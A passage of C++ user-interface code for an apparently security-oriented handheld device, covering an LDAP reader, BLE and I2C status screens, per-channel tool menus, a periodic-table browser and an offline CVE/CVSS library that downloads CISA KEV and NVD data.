        return make_prompt(vm, assets, "LDAP password", "not saved", "",
                           [&vm, id, prev = st.arg](const std::string& v) {
                               nav(vm, id, "run", prev + "|" + v);
                           });
    }
    if (st.name == "run") {
        // host|base|bind|pw  (pw may contain '|' — take remainder after 3rd '|')
        std::string host, base, bind, pw;
        size_t p0 = st.arg.find('|');
        if (p0 == std::string::npos) host = st.arg;
        else {
            host = st.arg.substr(0, p0);
            size_t p1 = st.arg.find('|', p0 + 1);
            if (p1 == std::string::npos) base = st.arg.substr(p0 + 1);
            else {
                base = st.arg.substr(p0 + 1, p1 - p0 - 1);
                size_t p2 = st.arg.find('|', p1 + 1);
                if (p2 == std::string::npos) bind = st.arg.substr(p1 + 1);
                else {
                    bind = st.arg.substr(p1 + 1, p2 - p1 - 1);
                    pw = st.arg.substr(p2 + 1);
                }
            }
        }
        return make_run(vm, assets, "LDAP Read", [host, base, bind, pw](Cancel& cancel, const Log& log, const Status&) {
            if (host.empty() || !valid_host(host)) {
                log("bad host");
                return;
            }
            const auto r = platform::ldap_read(host, base, bind, pw, 3000, cancel_ptr(cancel));
            if (!r.ok) {
                log(r.error.empty() ? "LDAP failed" : r.error);
                return;
            }
            for (const auto& line : r.lines) log(line);
        });
    }
    return ask_then(vm, assets, id, "LDAP host", tr("host IP"), default_gateway_hint(), "ask_base");
}

screen::InfoScreen::WorkerFn ble_status_info_worker(const char* name_sub, const char* svc_sub) {
    return [name_sub, svc_sub](Cancel& cancel, screen::InfoScreen::Fields& fields, std::string& status,
                               view::StatusPillKind& kind) {
        const auto r = platform::ble_status_probe(name_sub, svc_sub, 5, cancel_ptr(cancel));
        if (!r.ok) {
            fields.push_back({"error", r.error.empty() ? "BlueZ unavailable" : r.error});
            status = "error";
            kind = view::StatusPillKind::Error;
            return;
        }
        if (r.lines.empty()) {
            fields.push_back({"result", "no devices"});
            status = "missing";
            kind = view::StatusPillKind::Missing;
            return;
        }
        int i = 0;
        for (const auto& line : r.lines) {
            const auto colon = line.find(": ");
            if (ui::kLarge && i > 0 && colon != std::string::npos && colon < 12) {
                // "name: Foo" lines read better as their own label than as "#1  name: Foo".
                fields.push_back({line.substr(0, colon), line.substr(colon + 2)});
            } else {
                fields.push_back({i == 0 ? "device" : ("#" + std::to_string(i)), line});
            }
            ++i;
        }
        status = "ok";
        kind = view::StatusPillKind::Ok;
    };
}

Screen make_modules_accessory_status(VM& vm, AssetManager& assets, const char* title, uint8_t addr) {
    std::string err;
    const auto hits = platform::scan_all_i2c(err);
    bool present = false;
    for (const auto& h : hits) {
        if (h.address == addr) {
            present = true;
            break;
        }
    }
    std::vector<std::string> lines;
    if (!err.empty()) lines.push_back("I2C: " + err);
    lines.push_back(present ? sfmt("0x%02X present", addr) : sfmt("0x%02X not found (accessory)", addr));
    return make_results(vm, assets, title, std::move(lines));
}

// ---------------------------------------------------------------------------------------------
// ToolId::None helpers (info / ethernet link / GPS folder / Discovery filter)
// ---------------------------------------------------------------------------------------------

Screen make_none(VM& vm, AssetManager& assets, const Stage& st) {
    if (st.name == "ethlink") {
        screen::InfoScreen::Fields fields;
        for (const auto& line : ethernet_link_lines()) {
            const auto sp = line.find("  ");
            if (sp != std::string::npos) fields.push_back({line.substr(0, sp), line.substr(sp + 2)});
            else fields.push_back({"link", line});
        }
        const bool ok = !fields.empty() && fields[0].value.find("No ethernet") == std::string::npos;
        return make_info_card(vm, assets, "Link status", std::move(fields), ok ? "ok" : "none",
                              ok ? view::StatusPillKind::Ok : view::StatusPillKind::Missing);
    }
    if (st.name == "gpsfolder") {
        return make_prompt(vm, assets, tr("Captures folder"), tr("directory containing .csv captures"), captures_dir(),
                           [&vm](const std::string& v) {
                               const std::string p = trim(v);
                               if (!p.empty()) write_text_file(tools::config_file("captures_path.txt"), p + "\n");
                               vm.go_back();
                           });
    }
    if (st.name == "joystatus") return make_modules_accessory_status(vm, assets, "Unit Joystick", 0x63);
    if (st.name == "pahubstatus") return make_modules_accessory_status(vm, assets, "PaHub", 0x70);
    if (st.name == "filter") {
        return make_prompt(vm, assets, tr("Filter tools"), tr("substring (empty = all)"), vm.discovery_filter(),
                           [&vm](const std::string& v) {
                               vm.set_discovery_filter(trim(v));
                               vm.open_discovery();
                           });
    }
    if (st.name == "info") return make_info(vm, assets, tr("Info"), st.arg.empty() ? tr("(nothing)") : st.arg);
    return make_info(vm, assets, "Tool", "No tool selected");
}

} // namespace

// ---------------------------------------------------------------------------------------------
// Public API
// ---------------------------------------------------------------------------------------------

std::string tool_help_text(model::ToolId id) { return tool_help(id); }

std::unique_ptr<screen::KvxScreen> make_channel_tool_menu(viewmodel::BaseViewModel& vm, AssetManager& assets) {
    const auto& ch = vm.current_channel();
    const std::string cid = ch.id ? ch.id : "";
    const auto tools = model::available_tools_for_channel(ch.id);
    std::vector<MenuEntry> e;

    auto add_tool = [&](const model::ToolDesc* d) {
        const ToolId tid = d->id;
        MenuEntry entry{tr(d->label), [&vm, tid]() { vm.open_tool(tid); }, view::tool_icon(tid)};
        if (d->key) entry.launch_id = std::string("tool:") + d->key;
        e.push_back(std::move(entry));
    };
    auto add_by_id = [&](ToolId tid) {
        for (const auto* d : tools) {
            if (d->id == tid) {
                add_tool(d);
                return;
            }
        }
    };

    if (cid == "ethernet") {
        e.push_back({tr("Link status"), [&vm]() { nav(vm, ToolId::None, "ethlink"); }});
        for (const auto* d : tools) add_tool(d);
    } else if (cid == "uhf") {
        add_by_id(ToolId::UhfScan);
        add_by_id(ToolId::UhfRead);
        add_by_id(ToolId::UhfWrite);
        add_by_id(ToolId::UhfLocate);
        add_by_id(ToolId::UhfLibrary);
        add_by_id(ToolId::UhfLockKill);
        add_by_id(ToolId::UhfSettings);
    } else if (cid == "gps") {
        add_by_id(ToolId::GpsMap);
        add_by_id(ToolId::Recon);
        add_by_id(ToolId::GpsWardrivingMenu);
        add_by_id(ToolId::GpsSiteSurvey);
        add_by_id(ToolId::GpsTracker);
        add_by_id(ToolId::GpsConfigMenu);
    } else if (cid == "modules") {
        add_by_id(ToolId::CapProbe);
        add_by_id(ToolId::BusScan);
        add_by_id(ToolId::UnitScrollStatus);
        add_by_id(ToolId::UartShell);
        add_by_id(ToolId::PahubScan);
        add_by_id(ToolId::CompanionBins);
        add_by_id(ToolId::IButtonRead);
        add_by_id(ToolId::Pn532KillerUart);
        add_by_id(ToolId::UartLlm);
        if (platform::kDevice.has_caps_bus) { // Grove I2C accessories
            e.push_back({tr("Unit Joystick"), [&vm]() { nav(vm, ToolId::None, "joystatus"); }});
            e.push_back({tr("PaHub presence"), [&vm]() { nav(vm, ToolId::None, "pahubstatus"); }});
        }
    } else if (cid == "scripts") {
        add_by_id(ToolId::ScriptsRunner);
        add_by_id(ToolId::PcConnectScripts);
        add_by_id(ToolId::PcConnectHowTo);
    } else if (cid == "pcconnect") {
        add_by_id(ToolId::PcConnectDevices);
        add_by_id(ToolId::PcConnectHowTo);
        add_by_id(ToolId::PcConnectNeeds);
        add_by_id(ToolId::PcConnectScripts);
        add_by_id(ToolId::PcConnectExport);
    } else if (cid == "nfc") {
        // Quick actions first, then ADV-style nested menus.
        add_by_id(ToolId::NfcStatus);
        add_by_id(ToolId::NfcRead);
        add_by_id(ToolId::NfcEmulateNdef);
        add_by_id(ToolId::NfcWriteNdef);
        add_by_id(ToolId::NfcScan);
        add_by_id(ToolId::NfcLoad);
        add_by_id(ToolId::NfcErase);
        add_by_id(ToolId::NfcClassicMenu);
        add_by_id(ToolId::NfcTagsMenu);
        add_by_id(ToolId::NfcNdefMenu);
        add_by_id(ToolId::NfcLabMenu);
        add_by_id(ToolId::NfcParsersMenu);
        add_by_id(ToolId::NfcCompanionsMenu);
        add_by_id(ToolId::NfcConfigMenu);
    } else if (cid == "wifi" || cid == "ble") {
        // Recon (combined Wi-Fi + BLE + GPS tagged scan) leads both radio menus.
        {
            MenuEntry entry{tr("Recon"), [&vm]() { vm.open_tool(ToolId::Recon); }, view::tool_icon(ToolId::Recon)};
            entry.launch_id = "tool:recon";
            e.push_back(std::move(entry));
        }
        for (const auto* d : tools) add_tool(d);
    } else if (cid == "fm") {
        // World Radios first, then Si4713 hardware tools from the registry.
        for (const auto* d : tools) add_tool(d);
    } else {
        for (const auto* d : tools) add_tool(d);
    }
    return make_options(vm, assets, tr(ch.label ? ch.label : N_("Tools")), std::move(e));
}

Screen make_library_detail(VM& vm, AssetManager& assets, const std::string& title,
                           netlib::DetailFields fields) {
    screen::InfoScreen::Fields info;
    info.reserve(fields.size());
    for (auto& kv : fields) info.push_back({std::move(kv.first), std::move(kv.second)});
    return make_info_card(vm, assets, title, std::move(info));
}

// Periodic table. The browser reuses the generic CsvSheetScreen (library mode gives
// scroll/sort/search/filter for free); Enter opens an element's detail card.
const tools::ElementsData& elements_data(AssetManager& assets) {
    static tools::ElementsData d = [&] {
        std::string err;
        auto loaded = tools::load_elements(assets.resolve("files/elements.json").string(), err);
        return loaded;
    }();
    return d;
}

Screen make_elements(VM& vm, AssetManager& assets, const Stage& st) {
    const tools::ElementsData& d = elements_data(assets);

    if (st.name == "detail") {
        const tools::Element* e = tools::element_by_z(d, std::atoi(st.arg.c_str()));
        if (!e) return make_info(vm, assets, tr("Elements"), "Unknown element"); // i18n-ignore: error
        screen::InfoScreen::Fields info;
        for (auto& kv : tools::element_fields(*e)) info.push_back({std::move(kv.first), std::move(kv.second)});
        return make_info_card(vm, assets, e->symbol + "  " + e->name, std::move(info));
    }

    if (d.items.empty()) return make_info(vm, assets, tr("Elements"), "Element data not found"); // i18n-ignore: error

    // "list" = the searchable/sortable sheet; default = the classic periodic grid.
    if (st.name == "list") {
        auto sheet = std::make_unique<screen::CsvSheetScreen>(vm, assets, "", tr("Elements"),
                                                              tools::elements_table_csv(d), false, true);
        auto* raw = sheet.get();
        const int z_col = raw->library_col_index("Z");
        auto open_row = [&vm, raw, z_col](int data_row) {
            const std::string z = raw->library_cell(data_row, z_col);
            if (!z.empty()) nav(vm, ToolId::Elements, "detail", z);
        };
        sheet->set_library_enter(open_row);
        sheet->set_library_key([&vm](uint32_t key) {
            if (key == 't' || key == 'T') { nav(vm, ToolId::Elements, ""); return true; }
            return false;
        });
        sheet->set_library_extras([&vm](int) {
            return std::vector<view::widgets::ContextAction>{
                {tr("Periodic table"), view::ICON_CH_TOOLS, [&vm]() { nav(vm, ToolId::Elements, ""); }},
            };
        });
        // 6 open · 7 help (color legend) · 8 periodic table — same jobs as the grid.
        sheet->set_library_nav_mid(
            view::ICON_CHECK, open_row, view::ICON_INFO,
            [raw](int) {
                std::vector<view::widgets::ContextAction> acts;
                for (const auto& item : tools::category_legend()) {
                    acts.push_back({item.first, view::ICON_INFO, []() {}, false, false});
                }
                raw->open_context_menu(tr("Color legend"), std::move(acts));
            });
        sheet->set_library_nav8(view::ICON_CH_TOOLS, [&vm]() { nav(vm, ToolId::Elements, ""); });
        return sheet;
    }

    auto grid = std::make_unique<screen::ElementsTableScreen>(vm, assets, d);
    grid->set_on_select([&vm](int z) { nav(vm, ToolId::Elements, "detail", std::to_string(z)); });
    grid->set_on_list([&vm]() { nav(vm, ToolId::Elements, "list"); });
    return grid;
}

// Offline CVE/CVSS library (CISA KEV enriched with cve.org CVSS). Browse reuses the
// generic CsvSheetScreen (library mode); cvelib is the store (filter + 500 cap), so '/'
// re-queries the whole pack. Enter opens a CVE's detail card.

// The updater fetches the live CISA KEV catalog (always reachable, the known-exploited source)
// and merges CVSS from the current pack. New KEV entries stay unscored until the next bundled
// regen (scripts/build_cve_pack.py enriches CVSS from cve.org on the dev PC).
constexpr const char* kCveKevFeedUrl =
    "https://www.cisa.gov/sites/default/files/feeds/known_exploited_vulnerabilities.json";

// Fuller prebuilt packs, hosted in the dedicated kvxputer-cve data repo (like kvxputer-dicts).
// recent is a committed file; full is a Release asset (over GitHub's 100 MB file limit).
// Override by placing a URL in data_dir("cve")/full_url or recent_url.
constexpr const char* kCveFullUrl =
    "https://github.com/kvx17/kvxputer-cve/releases/latest/download/cve_full.sqlite";
constexpr const char* kCveRecentUrl =
    "https://github.com/kvx17/kvxputer-cve/releases/latest/download/cve_recent.sqlite";

std::string cve_tier_url(const char* tier, const char* fallback) {
    std::ifstream f(tools::data_dir("cve") + "/" + tier + "_url");
    std::string u;
    if (f && std::getline(f, u)) {
        while (!u.empty() && (u.back() == '\n' || u.back() == '\r' || u.back() == ' ')) u.pop_back();
        if (!u.empty()) return u;
    }
    return fallback;
}

const tools::CveData& cve_data(AssetManager& assets) {
    (void)assets;  // cvelib self-resolves (bundled or the updater's data_dir copy)
    return tools::cve_shared();
}

void cve_data_invalidate() { tools::cve_shared_invalidate(); }

Screen make_pocket_cvss(VM& vm, AssetManager& assets, const Stage& st) {
    const tools::CveData& d = cve_data(assets);

    if (st.name == "detail") {
        tools::CveEntry hit;
        const tools::CveEntry* c = tools::cve_by_id(d, st.arg);  // bundled KEV first
        if (!c && tools::cve_db_available() && tools::cve_db_get(st.arg, hit)) c = &hit;  // downloaded pack
        if (c) {
            screen::InfoScreen::Fields info;
            for (auto& kv : tools::cve_fields(*c)) info.push_back({std::move(kv.first), std::move(kv.second)});
            return make_info_card(vm, assets, c->id, std::move(info));
        }
        if (!tools::cve_is_id(st.arg)) return make_info(vm, assets, tr("Pocket CVSS"), "Unknown CVE"); // i18n-ignore: error
        // Not in the offline list: look it up live from the cve.org CVE Services API.
        const std::string id = st.arg;
        return make_info_card(
            vm, assets, id,
            [id](std::atomic<bool>& cancel, screen::InfoScreen::Fields& out, std::string& status,
                 view::StatusPillKind& kind) {
                (void)cancel;
                std::string body, err;
                if (!platform::curl_fetch("https://cveawg.mitre.org/api/cve/" + id, body, err)) {
                    out.push_back({N_("Result"), tr("Not in offline list")});
                    out.push_back({N_("Online"), sfmt(tr("connect to internet to look up (%s)"), err.c_str())});
                    status = N_("OFFLINE");
                    kind = view::StatusPillKind::Missing;
                    return;
                }
                tools::CveEntry e;
                if (!tools::cve_parse_record(body, e)) {
                    out.push_back({N_("Result"), "CVE not found on cve.org"}); // i18n-ignore: error
                    status = "FAILED"; // i18n-ignore: error
                    kind = view::StatusPillKind::Error;
                    return;
                }
                for (auto& kv : tools::cve_fields(e)) out.push_back({kv.first, kv.second});
                out.push_back({N_("Source"), tr("cve.org (live)")});
                status = "LIVE";
                kind = view::StatusPillKind::Ok;
            });
    }

    // Calculator needs no data; st.arg optionally seeds it from a vector string.
    if (st.name == "calc") return std::make_unique<screen::CvssCalcScreen>(vm, assets, st.arg);

    if (st.name == "decode") {
        return make_prompt(vm, assets, tr("Decode vector"), tr("paste a CVSS:3.1/... vector"), "",
                           [&vm](const std::string& v) { nav(vm, ToolId::PocketCvss, "calc", v); });
    }

    if (d.items.empty()) return make_info(vm, assets, tr("Pocket CVSS"), "CVE data not found"); // i18n-ignore: error

    if (st.name == "search") {
        return make_prompt(vm, assets, tr("Search CVE"), tr("vendor, product, CVE id or keyword"), "",
                           [&vm](const std::string& q) { nav(vm, ToolId::PocketCvss, "results", q); });
    }

    if (st.name == "osearch" && st.arg.empty()) {
        return make_prompt(vm, assets, tr("Search online"), tr("keyword or CVE id (needs internet)"), "",
                           [&vm](const std::string& q) { nav(vm, ToolId::PocketCvss, "osearch", q); });
    }
    if (st.name == "osearch") {
        // cve.org has no keyword API; query NVD (same CVE data + CVSS). Synchronous fetch.
        auto enc = [](const std::string& s) {
            static const char* hex = "0123456789ABCDEF";
            std::string o;
            for (unsigned char ch : s) {
                if (std::isalnum(ch) || ch == '-' || ch == '.' || ch == '_') o += static_cast<char>(ch);
                else { o += '%'; o += hex[ch >> 4]; o += hex[ch & 0xF]; }
            }
            return o;
        };
        std::string body, err;
        const std::string url =
            "https://services.nvd.nist.gov/rest/json/cves/2.0?resultsPerPage=50&keywordSearch=" + enc(st.arg);
        if (!platform::curl_fetch(url, body, err, 12)) {
            return make_info(vm, assets, tr("Online search"),
                             sfmt(tr("No connection (%s).\nOffline search still works from Search."), err.c_str()));
        }
        tools::CveData online;
        online.items = tools::cve_parse_nvd(body);
        if (online.items.empty())
            return make_info(vm, assets, tr("Online search"), sfmt(tr("No cve.org results for: %s"), st.arg.c_str()));
        int shown = 0, total = 0;
        auto sheet = std::make_unique<screen::CsvSheetScreen>(
            vm, assets, "", sfmt(tr("Online: %s"), st.arg.c_str()), tools::cve_search_csv(online, "", 500, shown, total),
            false, true);
        sheet->set_status_note(sfmt(trn("%d online result  -  Enter opens", "%d online results  -  Enter opens", shown), shown));
        auto* raw = sheet.get();
        const int id_col = raw->library_col_index("CVE");
        sheet->set_library_enter([&vm, raw, id_col](int data_row) {
            const std::string id = raw->library_cell(data_row, id_col);
            if (!id.empty()) nav(vm, ToolId::PocketCvss, "detail", id);
        });
        return sheet;
    }

    if (st.name == "update" && st.arg.empty()) {
        std::vector<MenuEntry> e;
        e.push_back({tr("Refresh known-exploited (live)"),
                     [&vm]() { nav(vm, ToolId::PocketCvss, "update", "kev"); }});
        e.push_back({tr("Download full library"), [&vm]() { nav(vm, ToolId::PocketCvss, "update", "full"); }});
        e.push_back({tr("Download recent library"),
                     [&vm]() { nav(vm, ToolId::PocketCvss, "update", "recent"); }});
        return make_options(vm, assets, tr("CVE data update"), std::move(e));
    }

    if (st.name == "update" && (st.arg == "full" || st.arg == "recent")) {
        const std::string url = st.arg == "full" ? cve_tier_url("full", kCveFullUrl)
                                                 : cve_tier_url("recent", kCveRecentUrl);
        const std::string label = st.arg == "full" ? tr("Full library") : tr("Recent library");
        return make_info_card(
            vm, assets, label,
            [url, label](std::atomic<bool>& cancel, screen::InfoScreen::Fields& out, std::string& status,
                         view::StatusPillKind& kind) {
                (void)cancel;
                std::string body, err;
                if (!platform::curl_fetch(url, body, err)) {
                    out.push_back({N_("Result"), "Download failed (" + err + ")"}); // i18n-ignore: error
                    out.push_back({"URL", url});
                    status = "FAILED"; // i18n-ignore: error
                    kind = view::StatusPillKind::Error;
                    return;
                }
                // Big tiers ship as a SQLite pack (queried on-disk, low RAM); install as cve.sqlite.
                std::error_code ec;
                std::filesystem::create_directories(tools::data_dir("cve"), ec);
                const std::string dest = tools::cve_db_path();
                const std::string tmp = dest + ".new";
                { std::ofstream f(tmp, std::ios::binary); f.write(body.data(), static_cast<std::streamsize>(body.size())); }
                std::filesystem::rename(tmp, dest, ec);
                if (ec || !tools::cve_db_available()) {
                    std::filesystem::remove(dest, ec);
                    out.push_back({N_("Result"), "Invalid or unsaveable pack"}); // i18n-ignore: error
                    status = "FAILED"; // i18n-ignore: error
                    kind = view::StatusPillKind::Error;
                    return;
                }
                cve_data_invalidate();
                out.push_back({N_("Installed"), label});
                out.push_back({N_("Library"), tools::cve_db_meta()});
                out.push_back({N_("Result"), tr("Reopen the tool to apply.")});
                status = N_("SAVED");
                kind = view::StatusPillKind::Ok;
            });
    }

    if (st.name == "update") {  // st.arg == "kev": live refresh (merge CVSS from current pack)
        return make_info_card(
            vm, assets,
            tr("CVE data update"), [&assets](std::atomic<bool>& cancel, screen::InfoScreen::Fields& out,
                                         std::string& status, view::StatusPillKind& kind) {
                (void)cancel;
                const tools::CveData& cur = cve_data(assets);
                const std::string cur_ver = cur.version;
                const size_t cur_n = cur.items.size();
                out.push_back({N_("Current"), cur_ver.empty() ? tr("(none)") : cur_ver});
                std::string body, err;
                if (!platform::curl_fetch(kCveKevFeedUrl, body, err)) {
                    out.push_back({N_("Result"), "Download failed (" + err + ")"}); // i18n-ignore: error
                    status = "FAILED"; // i18n-ignore: error
                    kind = view::StatusPillKind::Error;
                    return;
                }
                std::string perr;
                tools::CveData merged = tools::cve_merge_kev(body, cur, perr);
                if (merged.items.empty()) {
                    out.push_back({N_("Result"), "Invalid KEV data: " + (perr.empty() ? "empty" : perr)}); // i18n-ignore: error
                    status = "FAILED"; // i18n-ignore: error
                    kind = view::StatusPillKind::Error;
                    return;
                }
                out.push_back({N_("Latest"), merged.version});
                out.push_back({"CVEs", std::to_string(merged.items.size())});
                if (merged.version == cur_ver && merged.items.size() == cur_n) {
                    out.push_back({N_("Result"), tr("Already up to date")});
                    status = "OK";
                    kind = view::StatusPillKind::Ok;
                    return;
                }
                const std::string dir = tools::data_dir("cve");
                std::error_code ec;
                std::filesystem::create_directories(dir, ec);
                if (!tools::cve_write_json(merged, dir + "/cve_kev.json")) {
                    out.push_back({N_("Result"), "Could not save to " + dir}); // i18n-ignore: error
                    status = "FAILED"; // i18n-ignore: error
                    kind = view::StatusPillKind::Error;
                    return;
                }
                int unscored = 0;
                for (const auto& c : merged.items)
                    if (c.cvss < 0) ++unscored;
                cve_data_invalidate();  // next open reloads the new pack
                out.push_back({N_("Result"), tr("Updated. Reopen the tool to apply.")});
                if (unscored > 0)
                    out.push_back({N_("Note"), sfmt(trn("%d new, unscored until next release", "%d new, unscored until next release", unscored), unscored)});
                status = N_("SAVED");
                kind = view::StatusPillKind::Ok;
            });
    }

    if (st.name == "about") {
        screen::InfoScreen::Fields f = {{N_("Catalog"), d.version},
                                        {N_("Released"), d.date},
                                        {"KEV CVEs", std::to_string(d.items.size())},
                                        {N_("Source"), d.source}};
        if (tools::cve_db_available()) f.push_back({N_("Library"), tools::cve_db_meta()});
        return make_info_card(vm, assets, tr("Pocket CVSS"), std::move(f));
    }

    if (st.name == "results") {
        // An exact CVE-id query goes straight to the detail (offline, or live from cve.org).
        if (tools::cve_is_id(st.arg)) return make_pocket_cvss(vm, assets, Stage{"detail", st.arg});
        int shown = 0, total = 0;
        const std::string& query = st.arg;
        // Prefer a downloaded SQLite library (full/recent); else the bundled KEV JSON.
        std::string csv = tools::cve_db_available()
                              ? tools::cve_db_search_csv(query, 500, shown, total)
                              : tools::cve_search_csv(d, query, 500, shown, total);
        auto sheet = std::make_unique<screen::CsvSheetScreen>(
            vm, assets, "", query.empty() ? std::string(tr("Pocket CVSS")) : "CVE: " + query, std::move(csv), false, true);
        sheet->set_status_note(sfmt(tr("%d of %d  -  / search  o online"), shown, total));
        auto* raw = sheet.get();
        const int id_col = raw->library_col_index("CVE");
        sheet->set_library_enter([&vm, raw, id_col](int data_row) {
            const std::string id = raw->library_cell(data_row, id_col);
            if (!id.empty()) nav(vm, ToolId::PocketCvss, "detail", id);
        });
        const std::string online_q = query;
        sheet->set_library_key([&vm, online_q](uint32_t key) {
            if (key == 'o' || key == 'O') {
                nav(vm, ToolId::PocketCvss, "osearch", online_q.empty() ? std::string() : online_q);
                return true;
            }
            if (key == '/' || key == 's' || key == 'S') { nav(vm, ToolId::PocketCvss, "search"); return true; }
            return false;
        });
        return sheet;
    }

    // default: the tool home menu (arrow/enter driven — robust vs. key-remapped letters).
    std::vector<MenuEntry> e;
    e.push_back({tr("Search vulnerabilities"), [&vm]() { nav(vm, ToolId::PocketCvss, "search"); }});
    e.push_back({tr("Search online (cve.org)"), [&vm]() { nav(vm, ToolId::PocketCvss, "osearch"); }});
    e.push_back({tr("Browse all (by score)"), [&vm]() { nav(vm, ToolId::PocketCvss, "results"); }});
    e.push_back({tr("CVSS calculator"), [&vm]() { nav(vm, ToolId::PocketCvss, "calc"); }});
    e.push_back({tr("Decode a vector"), [&vm]() { nav(vm, ToolId::PocketCvss, "decode"); }});
    e.push_back({tr("Check for updates"), [&vm]() { nav(vm, ToolId::PocketCvss, "update"); }});
    e.push_back({tr("About / data version"), [&vm]() { nav(vm, ToolId::PocketCvss, "about"); }});
    return make_options(vm, assets, tr("Pocket CVSS"), std::move(e));
}

Screen make_discovered_networks(VM& vm, AssetManager& assets, const Stage& st) {
    if (st.name == "map") {
        app::ensure_discovery_map_layers_registered();
        return std::make_unique<screen::MapScreen>(vm, assets);
    }
    if (st.name == "detail" || st.name == "mapdetail") {
        auto fields = netlib::network_detail_fields(st.arg);
        const std::string title = st.arg.empty() ? tr("Network") : st.arg;
        return make_library_detail(vm, assets, i18n::clip(title, 28),
                                   std::move(fields));
    }
    if (st.name == "search" && st.arg.empty()) {
        return make_prompt(vm, assets, tr("Search networks"), tr("SSID, BSSID or vendor"), "",
                           [&vm](const std::string& q) { nav(vm, ToolId::DiscoveredNetworks, "search", q); });
    }
    // Default list, or search results when st.name == "search" with a query. Both query the DB.
    const bool searching = st.name == "search";
    auto built = searching ? netlib::search_discovered_sheet(st.arg) : netlib::build_discovered_sheet();
    auto sheet = std::make_unique<screen::CsvSheetScreen>(
        vm, assets, "", searching ? sfmt(tr("Search: %s"), st.arg.c_str()) : tr("Discovered Networks"),
        std::move(built.bytes), false, true);
    if (!built.status_note.empty()) sheet->set_status_note(std::move(built.status_note));
    auto* raw = sheet.get();
    const int bssid_col = raw->library_col_index("BSSID");
    const int ssid_col = raw->library_col_index("SSID");
    auto open_detail = [&vm, raw, bssid_col, ssid_col](int data_row) {
        std::string id = raw->library_cell(data_row, bssid_col);
        if (id.empty()) id = raw->library_cell(data_row, ssid_col);
        if (id.empty()) return;
        nav(vm, ToolId::DiscoveredNetworks, "detail", id);
    };
    auto open_map = [&vm, raw, bssid_col, ssid_col](int data_row) {
        const std::string id =
            netlib::network_identity(raw->library_cell(data_row, bssid_col),
                                     raw->library_cell(data_row, ssid_col));
        if (id.empty()) return;
        nav(vm, ToolId::DiscoveredNetworks, "map", id);
    };
    sheet->set_library_enter(open_detail);
    sheet->set_library_nav_mid(view::ICON_INFO, open_detail, view::ICON_CH_GPS, open_map);
    sheet->set_library_extras([open_map](int data_row) {
        std::vector<view::widgets::ContextAction> extras;
        // i18n: max 168 px at 14
        extras.push_back({tr("Show on Map"), view::ICON_CH_GPS, [open_map, data_row]() { open_map(data_row); }});
        return extras;
    });
    sheet->set_library_key([&vm](uint32_t key) {
        if (key == '/' || key == 's' || key == 'S') { nav(vm, ToolId::DiscoveredNetworks, "search"); return true; }
        return false;
    });
    return sheet;
}

Screen make_discovered_devices(VM& vm, AssetManager& assets, const Stage& st) {
    if (st.name == "map") {
        app::ensure_discovery_map_layers_registered();
        return std::make_unique<screen::MapScreen>(vm, assets);
    }
    if (st.name == "detail" || st.name == "mapdetail") {
        auto fields = netlib::device_detail_fields(st.arg);
        const std::string title = st.arg.empty() ? tr("Device") : st.arg;
        return make_library_detail(vm, assets, i18n::clip(title, 28),
                                   std::move(fields));
    }
    auto built = netlib::build_discovered_devices_sheet();
    auto sheet = std::make_unique<screen::CsvSheetScreen>(vm, assets, "", tr("Discovered Devices"),
                                                          std::move(built.bytes), false, true);
    if (!built.status_note.empty()) sheet->set_status_note(std::move(built.status_note));
    auto* raw = sheet.get();
    const int addr_col = raw->library_col_index("Address");
    const int name_col = raw->library_col_index("Name");
    auto open_detail = [&vm, raw, addr_col, name_col](int data_row) {
        std::string id = raw->library_cell(data_row, addr_col);
        if (id.empty()) id = raw->library_cell(data_row, name_col);
        if (id.empty()) return;
        nav(vm, ToolId::DiscoveredDevices, "detail", id);
    };
    auto open_map = [&vm, raw, addr_col, name_col](int data_row) {
        const std::string id =
            netlib::network_identity(raw->library_cell(data_row, addr_col),
                                     raw->library_cell(data_row, name_col));
        if (id.empty()) return;
        nav(vm, ToolId::DiscoveredDevices, "map", id);
    };
    sheet->set_library_enter(open_detail);
    sheet->set_library_nav_mid(view::ICON_INFO, open_detail, view::ICON_CH_GPS, open_map);
    sheet->set_library_extras([open_map](int data_row) {
        std::vector<view::widgets::ContextAction> extras;
        // i18n: max 168 px at 14
        extras.push_back({tr("Show on Map"), view::ICON_CH_GPS, [open_map, data_row]() { open_map(data_row); }});
        return extras;
    });
    return sheet;
}

Screen make_my_networks(VM& vm, AssetManager& assets, const Stage& st) {
    if (st.name == "detail") {
        auto fields = netlib::my_network_detail_fields(st.arg);
        const std::string title = st.arg.empty() ? tr("Network") : st.arg;
        return make_library_detail(vm, assets, i18n::clip(title, 28),
                                   std::move(fields));
    }
    if (st.name == "scans") {
        const std::string ssid = st.arg;
        auto built = netlib::build_past_scans_sheet(ssid);
        auto sheet = std::make_unique<screen::CsvSheetScreen>(vm, assets, "", ssid.empty() ? tr("Past scans") : ssid,
                                                              std::move(built.bytes), false, true);
        if (!built.status_note.empty()) sheet->set_status_note(std::move(built.status_note));
        sheet->set_library_back([&vm]() { nav(vm, ToolId::MyNetworks, ""); });
        auto* raw = sheet.get();
        const int bssid_col = raw->library_col_index("BSSID");
        const int ssid_col = raw->library_col_index("SSID");
        sheet->set_library_enter([&vm, raw, bssid_col, ssid_col](int data_row) {
            std::string id = raw->library_cell(data_row, bssid_col);
            if (id.empty()) id = raw->library_cell(data_row, ssid_col);
            if (id.empty()) return;
            nav(vm, ToolId::DiscoveredNetworks, "detail", id);
        });
        return sheet;
    }

    auto built = netlib::build_my_networks_sheet();
    auto sheet = std::make_unique<screen::CsvSheetScreen>(vm, assets, "", tr("My Networks"), std::move(built.bytes),
                                                          false, true);
    if (!built.status_note.empty()) sheet->set_status_note(std::move(built.status_note));

    const bool nmcli_ok = built.nmcli_ok;
    auto* raw = sheet.get();
    const int ssid_col = raw->library_col_index("SSID");
    const int profile_col = raw->library_col_index("Profile");
    const int connected_col = raw->library_col_index("Connected");

    auto open_scans = [&vm](const std::string& ssid) {
        if (ssid.empty()) return;
        nav(vm, ToolId::MyNetworks, "scans", ssid);
    };
    auto open_detail = [&vm](const std::string& ssid) {
        if (ssid.empty()) return;
        nav(vm, ToolId::MyNetworks, "detail", ssid);
    };

    sheet->set_library_enter([open_detail, raw, ssid_col](int data_row) {
        open_detail(raw->library_cell(data_row, ssid_col));
    });

    sheet->set_library_extras(
        [raw, ssid_col, profile_col, connected_col, nmcli_ok, open_scans, open_detail](int data_row) {
            std::vector<view::widgets::ContextAction> extras;
            const std::string ssid = raw->library_cell(data_row, ssid_col);
            extras.push_back({tr("Details"), view::ICON_INFO, [open_detail, ssid]() { open_detail(ssid); }});
            // i18n: max 168 px at 14
